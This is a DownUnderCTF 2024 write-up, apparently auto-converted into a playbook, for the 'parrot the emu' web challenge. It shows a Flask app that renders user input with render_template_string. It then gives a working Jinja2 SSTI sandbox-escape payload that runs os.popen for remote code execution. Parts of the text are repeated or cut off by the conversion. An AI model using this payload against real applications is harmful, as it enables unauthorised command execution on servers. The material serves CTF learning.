---
id: challenge-parrot-the-emu-2d4b90
name: parrot the emu
description: Solved by: @siunam 993 solves / 100 points Author: @richighimi Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [parrot the emu, command_injection, downunderctf 2024, parrot, emu]
tools: [burpsuite, python, file]
artifacts: [.zip, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-cd9d80b0eb86
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# parrot the emu

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-cd9d80b0eb86.json` (`TECH-3189623829F18514`)
**Source validation:** `imported`

## When to use

- parrot the emu
- command_injection
- DownUnderCTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can talk to the Emu named "Parrot" by submitting something? Let's try to submit a random text: Hmm... It seems like we can chat with the Emu, and it'll repeat the same thing that we just submitted? Burp Suite HTTP history: When we click the "Submit" button, it'll send a POST request to / with parameter user_input. There's no much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing this application's

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/parrot-the-emu)-[2024.07.08|15:11:40(HKT)]
└> file parrot-the-emu.zip
parrot-the-emu.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/parrot-the-emu)-[2024.07.08|15:11:41(HKT)]
└> unzip parrot-the-emu.zip
Archive:  parrot-the-emu.zip
   creating: parrot-the-emu/
   creating: parrot-the-emu/main-app/
   creating: parrot-the-emu/main-app/static/
   creating: parrot-the-emu/main-app/static/css/
  inflating: parrot-the-emu/main-app/static/css/styles.css
   creating: parrot-the-emu/main-app/templates/
  inflating: parrot-the-emu/main-app/templates/index.html
 extracting: parrot-the-emu/main-app/flag
  inflating: parrot-the-emu/main-app/app.py
 extracting: parrot-the-emu/main-app/requirements.txt
```

**Expected:** [...] Talk to our Emu named Parrot? {% for speaker, message in chat_log %} {{ speaker }} {{ message }} {% endfor %} Enter something: Submit [...]

### 2. Enumeration (command 2)

Index page: In here, we can talk to the Emu named "Parrot" by submitting something? Let's try to submit a random text: Hmm... It seems like we can chat with the Emu, and it'll repeat the same thing that we just submitted? Burp Suite HTTP history: When we click the "Submit" button, it'll send a POST request to / with parameter user_input. There's no much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing this application's

```python
from flask import Flask, render_template, request, render_template_string

app = Flask(__name__)

@app.route('/', methods=['GET', 'POST'])
def vulnerable():
    chat_log = []

    if request.method == 'POST':
        user_input = request.form.get('user_input')
        try:
            result = render_template_string(user_input)
        except Exception as e:
            result = str(e)

        chat_log.append(('User', user_input))
        chat_log.append(('Emu', result))
    
    return render_template('index.html', chat_log=chat_log)

if __name__ == '__main__':
    app.run(debug=True, port=80)
```

**Expected:** [...] Talk to our Emu named Parrot? {% for speaker, message in chat_log %} {{ speaker }} {{ message }} {% endfor %} Enter something: Submit [...]

### 3. Exploitation

To proof we can exploit this SSTI vulnerability on the web application, we can send the following POST request to / with parameter user_input value {{ 7*7 }}: Nice! Our user input $7 * 7$ gets rendered by the Jinja template engine, which is $49$! But... How can we read the flag file's content? In SSTI vulnerability, usually we can achieve Remote Code Execution (RCE). To do so, we need to find a way to escape from the sandbox and recover access the regular Python execution flow by abusing Python'

**Expected:** {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("ls").read()}}{%endif%}{% endfor %}

## Placeholders to review

`HKT`, `GET`, `POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
